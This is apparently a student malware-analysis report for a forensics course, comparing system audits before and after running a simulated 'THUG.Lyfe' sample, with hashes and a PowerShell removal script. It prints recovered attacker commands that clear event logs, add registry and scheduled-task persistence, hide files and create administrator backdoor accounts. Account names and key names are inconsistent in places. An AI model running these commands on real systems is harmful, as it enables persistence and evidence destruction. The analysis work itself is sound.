<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>THUG.Lyfe Malware Analysis - System Audit Comparison</title>
</head>
<body>
    <header>
        <h1>🛡️ THUG.Lyfe Threat Group Investigation</h1>
        <p><strong>System Audit Comparison & Fact Finding</strong></p>
        <hr>
        <p><strong>Course:</strong> FOR 350 - Malware Analysis</p>
        <p><strong>Author:</strong> Connor East</p>
        <p><strong>Date:</strong> October 25, 2025</p>
    </header>

    <nav>
        <h3>Table of Contents</h3>
        <ul>
            <li><a href="#executive-summary">Executive Summary</a></li>
            <li><a href="#evidence">Original Evidence</a></li>
            <li><a href="#findings">Key Findings</a></li>
            <li><a href="#anti-forensics">Anti-Forensics</a></li>
            <li><a href="#remediation">Remediation</a></li>
        </ul>
    </nav>
    <hr>

    <main>
        <section id="executive-summary">
            <h2>Executive Summary</h2>
            <p>This forensic analysis compares two system audits: a baseline audit (SystemAudit-prior.csv) taken before malware execution and a post-infection audit (SystemAudit.csv) taken after running "thug_simulator.exe". The investigation reveals sophisticated malware behavior combining persistence mechanisms with aggressive anti-forensics techniques designed to conceal the attack.</p>

            <h3>⚠️ Assessment</h3>
            <p>The attack demonstrates <strong>advanced threat actor capabilities</strong> with a clear focus on persistence, privilege escalation, and evidence destruction. The comprehensive anti-forensics measures indicate awareness of digital forensic techniques and deliberate attempts to evade detection and analysis.</p>

            <h3>Known THUG.Lyfe Malware</h3>
            <ul>
                <li><code>svchost.exe</code> - MD5: <code>5207fe630502c3ff2515dd49683c9b2e</code> (Masquerading as legitimate Windows service)</li>
                <li><code>SecurityAdvisory.docm</code> - Malicious document</li>
                <li><code>FrontPage.jpg</code> - Suspicious image file</li>
            </ul>

            <h3>System Activity Summary</h3>
            <ul>
                <li><strong>User Activity Concealment:</strong> 35 recent file shortcuts cleared</li>
                <li><strong>Persistence Established:</strong> 2 registry keys modified, 1 scheduled task created</li>
                <li><strong>Privilege Escalation:</strong> 2 administrative accounts created with hardcoded passwords</li>
                <li><strong>Service Manipulation:</strong> 6 legitimate Windows services activated for camouflage</li>
            </ul>

            <h3>Created Files (C:\Users\All Users\*)</h3>
            <ul>
                <li><code>account.dat</code></li>
                <li><code>apps.dat</code></li>
                <li><code>autorun.dat</code></li>
                <li><code>config.dat</code></li>
                <li><code>connections.dat</code></li>
                <li><code>dns.dat</code></li>
                <li><code>jobs.dat</code></li>
                <li><code>network.dat</code></li>
                <li><code>services.dat</code></li>
                <li><code>userlist.dat</code></li>
            </ul>
        </section>
        <hr>

        <section id="evidence">
            <h2>Original Evidence</h2>
            <p>The evidence provided has the following MD5 hashes:</p>
            <table border="1" cellpadding="8" cellspacing="0">
                <thead>
                    <tr>
                        <th>File</th>
                        <th>MD5 Hash</th>
                    </tr>
                </thead>
                <tbody>
                    <tr>
                        <td><code>data1.bin</code></td>
                        <td><code>92910b8ec24ace49e3a6eecf3670ff57</code></td>
                    </tr>
                    <tr>
                        <td><code>data2.bin</code></td>
                        <td><code>5207fe630502c3ff2515dd49683c9b2e</code></td>
                    </tr>
                    <tr>
                        <td><code>data3.bin</code></td>
                        <td><code>7fd126c4884e6d837e2ba80208163cfe</code></td>
                    </tr>
                    <tr>
                        <td><code>data4.bin</code></td>
                        <td><code>6a2366799b5474a70e782666fb074e9f</code></td>
                    </tr>
                    <tr>
                        <td><code>thug_simulator.exe</code></td>
                        <td><code>5682fbfe820380bb5ffcba682eacbc0a</code></td>
                    </tr>
                    <tr>
                        <td><code>thuglyfe.zip</code></td>
                        <td><code>b2662574a0ea125347cdab991829a913</code></td>
                    </tr>
                </tbody>
            </table>
        </section>
        <hr>

        <section id="findings">
            <h2>Analysis By Category</h2>

            <h3>🔧 Windows Services [HIGH PRIORITY]</h3>
            <p><strong>Items Found:</strong> 7 | <strong>Location:</strong> System Services &amp; Tasks</p>
            <p>Six Windows services changed from 'Stopped' to 'Running' between audits. These are legitimate system services that typically start during Windows updates or maintenance activities. Under the context of these turning on following the installation of malware, malware can hide inside legitimate processes so they don't get flagged by security software.</p>

            <h4>Services Changed:</h4>
            <ul>
                <li>Capability Access Manager Service</li>
                <li>Client License Service</li>
                <li>Microsoft Password Container</li>
                <li>Program Compatibility Assistant Server</li>
                <li>Windows Backup</li>
                <li>Windows Modules Installer</li>
            </ul>

            <h4>Task Created:</h4>
            <ul>
                <li><code>WindowsUpdateCheck</code> scheduled task</li>
            </ul>
            <p><strong>⚠️ Warning:</strong> This task runs a malicious <code>svchost.exe</code> from <code>C:\ProgramData\SecurityUpdate\</code>. The fact that both the folder and the svchost instance are obfuscated shows malicious intent.</p>

            <hr>

            <h3>👥 Users & Groups [HIGH PRIORITY]</h3>
            <p><strong>Items Found:</strong> 2 | <strong>Location:</strong> User Groups and Local Users</p>
            <p>Between the audits, two users were created with hardcoded passwords. Both have administrator privileges.</p>

            <table border="1" cellpadding="8" cellspacing="0">
                <thead>
                    <tr>
                        <th>Created User</th>
                        <th>Password</th>
                        <th>Group Membership</th>
                    </tr>
                </thead>
                <tbody>
                    <tr>
                        <td><code>Administators</code></td>
                        <td><code>Secur1ty@2025</code></td>
                        <td>Users, Administrators</td>
                    </tr>
                    <tr>
                        <td><code>SYSTEM_SERVICE</code></td>
                        <td><code>SVC@Admin99</code></td>
                        <td>Users, Administrators</td>
                    </tr>
                </tbody>
            </table>

            <hr>

            <h3>📝 Registry Keys [HIGH PRIORITY]</h3>
            <p><strong>Items Found:</strong> 2 | <strong>Location:</strong> Registry [HKCU]</p>
            <p>Two registry keys were edited for the purpose of establishing persistence. Both registry keys now point to a malicious svchost.exe created by the THUG.lyfe malware.</p>

            <table border="1" cellpadding="8" cellspacing="0">
                <thead>
                    <tr>
                        <th>Registry Key</th>
                        <th>Registry Location</th>
                        <th>Data</th>
                    </tr>
                </thead>
                <tbody>
                    <tr>
                        <td><code>WindowsDefender</code></td>
                        <td><code>HKCU\Software\Microsoft\Windows\CurrentVersion\Run</code></td>
                        <td><code>C:\ProgramData\SecurityUpdate\svchost.exe</code></td>
                    </tr>
                    <tr>
                        <td><code>SYSTEM_SERVICE</code></td>
                        <td><code>HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce</code></td>
                        <td><code>C:\ProgramData\SecurityUpdate\svchost.exe</code></td>
                    </tr>
                </tbody>
            </table>

            <p>The malicious <code>svchost.exe</code> file was created under <code>C:\ProgramData\SecurityUpdate</code> with a creation time of 2025-10-26T04:02:52.2257329Z. This was following the running of the THUG.lyfe malware. The MD5 Hash of this file matches the MD5 hash for the Image_Downloader.exe present in previous analysis.</p>

            <hr>

            <h3>🦠 Malware Files [HIGH PRIORITY]</h3>
            <p><strong>Items Found:</strong> 3</p>
            <p>Three malicious files were located. All of these files have matching MD5 hashes to the files located in the original security report, confirming the threat actor is "THUG.lyfe".</p>

            <table border="1" cellpadding="8" cellspacing="0">
                <thead>
                    <tr>
                        <th>File</th>
                        <th>Location</th>
                        <th>MD5 Hash</th>
                    </tr>
                </thead>
                <tbody>
                    <tr>
                        <td><code>svchost.exe</code></td>
                        <td><code>C:\Users\All Users\SecurityUpdate</code></td>
                        <td><code>5207fe630502c3ff2515dd49683c9b2e</code></td>
                    </tr>
                    <tr>
                        <td><code>SecurityAdvisory.docm</code></td>
                        <td><code>C:\Users\IEUser\Documents</code></td>
                        <td><code>92910b8ec24ace49e3a6eecf3670ff57</code></td>
                    </tr>
                    <tr>
                        <td><code>frontpage.jpg</code></td>
                        <td><code>C:\Users\public\pictures\</code></td>
                        <td><code>6a2366799b5474a70e782666fb074e9f</code></td>
                    </tr>
                </tbody>
            </table>

            <hr>

            <h3>📄 .dat File Creation [LOW PRIORITY]</h3>
            <p><strong>Items Found:</strong> 10 | <strong>Location:</strong> C:\Users\All Users</p>
            <p>The ThugLyfe malware performs host and network information enumeration. By understanding how the system works at a fundamental level, the malware can adapt to new paths. All of the files are non-dangerous following the actual malware having been run. Immediate removal of these files is recommended for system functionality and security reasons.</p>

            <table border="1" cellpadding="8" cellspacing="0">
                <thead>
                    <tr>
                        <th>File</th>
                        <th>Creation Time</th>
                        <th>Purpose</th>
                    </tr>
                </thead>
                <tbody>
                    <tr>
                        <td><code>accounts.dat</code></td>
                        <td>10/25/2025 9:06:04</td>
                        <td>Lists all accounts and SID Numbers</td>
                    </tr>
                    <tr>
                        <td><code>apps.dat</code></td>
                        <td>10/25/2025 9:06:04</td>
                        <td>Lists HKEY registry keys for installed programs</td>
                    </tr>
                    <tr>
                        <td><code>autorun.dat</code></td>
                        <td>10/25/2025 9:06:04</td>
                        <td>Lists items scheduled to autorun</td>
                    </tr>
                    <tr>
                        <td><code>config.dat</code></td>
                        <td>10/25/2025 9:06:04</td>
                        <td>Lists base hardware information</td>
                    </tr>
                    <tr>
                        <td><code>connections.dat</code></td>
                        <td>10/25/2025 9:06:04</td>
                        <td>Lists all active connections [Open Ports]</td>
                    </tr>
                    <tr>
                        <td><code>dns.dat</code></td>
                        <td>10/25/2025 9:06:04</td>
                        <td>Tests DNS monitoring and network connectivity</td>
                    </tr>
                    <tr>
                        <td><code>jobs.dat</code></td>
                        <td>10/25/2025 9:06:04</td>
                        <td>Lists all active applications and jobs in the queue</td>
                    </tr>
                    <tr>
                        <td><code>network.dat</code></td>
                        <td>10/25/2025 9:06:04</td>
                        <td>Lists ethernet status to confirm network connectivity</td>
                    </tr>
                    <tr>
                        <td><code>services.dat</code></td>
                        <td>10/25/2025 9:06:04</td>
                        <td>Lists all active services</td>
                    </tr>
                    <tr>
                        <td><code>userlist.dat</code></td>
                        <td>10/25/2025 9:06:04</td>
                        <td>Lists all accounts</td>
                    </tr>
                </tbody>
            </table>
        </section>
        <hr>

        <section id="anti-forensics">
            <h2>Anti-Forensics Techniques</h2>

            <h3>🚨 Overview</h3>
            <p>The THUG.lyfe threat group employed a <strong>multi-layered anti-forensics strategy</strong> designed to systematically eliminate evidence of their activities. This section documents three distinct categories of evidence destruction detected between baseline and post-infection audits.</p>

            <hr>

            <h3>🗑️ Event Log Removal [CRITICAL]</h3>
            <p>Three critical Windows event logs were completely cleared on <code>2025-10-26T04:06:15Z</code> by the IEuser account.</p>

            <table border="1" cellpadding="8" cellspacing="0">
                <thead>
                    <tr>
                        <th>Log Type</th>
                        <th>Event ID</th>
                        <th>Cleared By</th>
                        <th>Timestamp</th>
                    </tr>
                </thead>
                <tbody>
                    <tr>
                        <td>Security</td>
                        <td>1102</td>
                        <td>IEuser</td>
                        <td>2025-10-26T04:06:15Z</td>
                    </tr>
                    <tr>
                        <td>System</td>
                        <td>104</td>
                        <td>IEuser</td>
                        <td>2025-10-26T04:06:15Z</td>
                    </tr>
                    <tr>
                        <td>Application</td>
                        <td>104</td>
                        <td>IEuser</td>
                        <td>2025-10-26T04:06:15Z</td>
                    </tr>
                </tbody>
            </table>

            <h4>Commands Used:</h4>
            <pre>
wevtutil cl Security >nul 2>&1
wevtutil cl System >nul 2>&1
wevtutil cl Application >nul 2>&1
            </pre>

            <h4>Forensics Implication:</h4>
            <p>This action is a clear indicator of malicious intent. Legitimate system maintenance never requires clearing Security logs. The timing (immediately after malware execution) and the use of output redirection (<code>>nul 2>&1</code>) to hide the commands demonstrate deliberate evidence destruction.</p>

            <h4>❌ Artifacts Lost:</h4>
            <ul>
                <li>Process creation events (Event ID 4688)</li>
                <li>Account logon events (Event ID 4624/4625)</li>
                <li>Service installation/modification events (Event ID 4697, 7045)</li>
                <li>Scheduled task creation events (Event ID 4698)</li>
                <li>Registry modification events</li>
                <li>Failed authentication attempts</li>
            </ul>

            <h4>✅ Artifacts Remaining:</h4>
            <p>Despite the clearing, the act of clearing itself was recorded:</p>
            <ul>
                <li>Event ID 1102 in Security.evtx: "The audit log was cleared"</li>
                <li>Event ID 104 in System.evtx: "The System log file was cleared"</li>
                <li>Event ID 104 in Application.evtx: "The Application log file was cleared"</li>
            </ul>

            <hr>

            <h3>📝 Asefa.bat Detection [HIGH PRIORITY]</h3>
            <p>A batch file was created and deleted during execution. The file was originally created in the <code>C:\ProgramData</code> file location and was an integral part of this malware's capabilities.</p>

            <h4>Target Filename:</h4>
            <p><code>C:\ProgramData\asefa.bat</code> - File created and executed, then deleted</p>

            <h4>Key Commands Executed by asefa.bat:</h4>
            <pre>
# System Enumeration
systeminfo
ipconfig /all
netstat -ano
net user
net localgroup administrators
tasklist /v
schtasks /query /fo LIST /v
wmic product get name,version
wmic startup get caption,command

# Persistence Establishment
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "SecurityUpdater" /t REG_SZ /d "C:\ProgramData\SecurityUpdate\updater.exe" /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v "SystemCheck" /t REG_SZ /d "C:\ProgramData\SecurityUpdate\updater.exe" /f
schtasks /create /tn "SecurityUpdateTask" /tr "C:\ProgramData\SecurityUpdate\updater.exe" /sc onlogon /ru SYSTEM /f

# File Hiding
attrib +h +s C:\ProgramData\sysinfo.txt
attrib +h +s C:\ProgramData\netconfig.txt
attrib +h +s C:\ProgramData\netstat.txt
attrib +h +s C:\ProgramData\users.txt
attrib +h +s C:\ProgramData\admins.txt
attrib +h +s C:\ProgramData\processes.txt
attrib +h +s C:\ProgramData\tasks.txt
attrib +h +s C:\ProgramData\software.txt
attrib +h +s C:\ProgramData\startup.txt
attrib +h +s C:\ProgramData\SecurityUpdate

# Malicious User Creation
net user Adminstator Security@2025 /add
net user /add SYSTEM_SERVICE SVC@Admin99
net localgroup Administrators SUPPORT_2734272 /add
net localgroup Administrators Adminstrator /add
            </pre>

            <hr>

            <h3>🗂️ Windows File Deletion [MEDIUM PRIORITY]</h3>
            <p><strong>35 Windows Recent Files</strong> (.lnk shortcuts) were systematically deleted from:</p>
            <p><code>C:\Users\IEUser\AppData\Roaming\Microsoft\Windows\Recent\</code></p>

            <h4>Command Used:</h4>
            <pre>del /F /Q "%APPDATA%\Microsoft\Windows\Recent\*.*" >nul 2>&1</pre>

            <h4>Files Deleted (Partial List):</h4>
            <ul>
                <li>FindContent.ps1.lnk</li>
                <li>SystemAudit.lnk</li>
                <li>SystemAudit-prior.csv.lnk</li>
                <li>SystemAudit.csv.lnk</li>
                <li>malwareshutdown.ps1.lnk</li>
                <li>hash-detection.csv.lnk</li>
                <li>ThreatHuntingLab_Artifacts.txt.lnk</li>
                <li>Desktop.lnk</li>
                <li>Documents.lnk</li>
                <li>Downloads.lnk</li>
                <li>...and 25 more files</li>
            </ul>

            <h4>Forensic Impact:</h4>
            <p>Recent Files are invaluable for timeline reconstruction because they show what files the user accessed (with timestamps), reveal what folders were browsed, indicate what applications were launched, and provide context for user behavior. By deleting these, the attacker eliminated a critical timeline artifact that would have shown:</p>
            <ul>
                <li>When the malware sample was downloaded</li>
                <li>What analysis tools were used</li>
                <li>What documents were accessed</li>
                <li>What folders were explored</li>
            </ul>
        </section>
        <hr>

        <section id="remediation">
            <h2>Removal & Remediation Script</h2>

            <p>Following the collection of the artifacts listed in the previous sections, a PowerShell script was created to remove all artifacts and services left by the execution of the malware on the system. The script is available as <code>malwareshutdown2.ps1</code>.</p>

            <h3>PowerShell Removal Commands:</h3>
            <pre>
# Remove Malicious Users
Remove-LocalUser -Name "Administators" -Confirm:$false
Remove-LocalUser -Name "SYSTEM_SERVICE" -Confirm:$false

# Remove Registry Keys
Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsDefender" -Force -Confirm:$false
Remove-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce" -Name "SYSTEM_SERVICE" -Force -Confirm:$false

# Remove Scheduled Task
Unregister-ScheduledTask -TaskName "WindowsUpdateCheck" -Confirm:$false

# Remove Malicious Directories
Remove-Item -Path "C:\Users\All Users\SecurityUpdate" -Recurse -Force

# Remove Malicious Files
Remove-Item -Path "C:\Users\IEUser\Documents\SecurityAdvisory.docm", "C:\Users\public\pictures\frontpage.jpg", "C:\Users\All Users\accounts.dat", "C:\Users\All Users\apps.dat", "C:\Users\All Users\autorun.dat", "C:\Users\All Users\config.dat", "C:\Users\All Users\dns.dat", "C:\Users\All Users\jobs.dat", "C:\Users\All Users\network.dat", "C:\Users\All Users\services.dat", "C:\Users\All Users\userlist.dat" -Force
            </pre>

            <h3>Immediate Actions Required:</h3>
            <ol>
                <li>Disconnect affected systems from network</li>
                <li>Run removal script with administrative privileges</li>
                <li>Verify all malicious users are removed</li>
                <li>Check for additional persistence mechanisms</li>
                <li>Review all administrative accounts</li>
                <li>Verify all registry keys have been cleaned</li>
                <li>Confirm all scheduled tasks are legitimate</li>
            </ol>

            <h3>Post-Remediation Steps:</h3>
            <ol>
                <li>Reset all administrative passwords</li>
                <li>Review and restore event logs from backup (if available)</li>
                <li>Scan for additional IOCs (Indicators of Compromise)</li>
                <li>Monitor for re-infection attempts</li>
                <li>Update security monitoring rules</li>
                <li>Implement additional security controls</li>
                <li>Document lessons learned</li>
            </ol>
        </section>
    </main>
    <hr>

    <footer>
        <p><strong>&copy; 2025 FOR 350 - Malware Analysis</strong></p>
        <p>Division of Information Technology & Sciences</p>
        <p>Department of Computer & Digital Forensics</p>
        <p>Professor: Duane Dunston</p>
    </footer>
</body>
</html>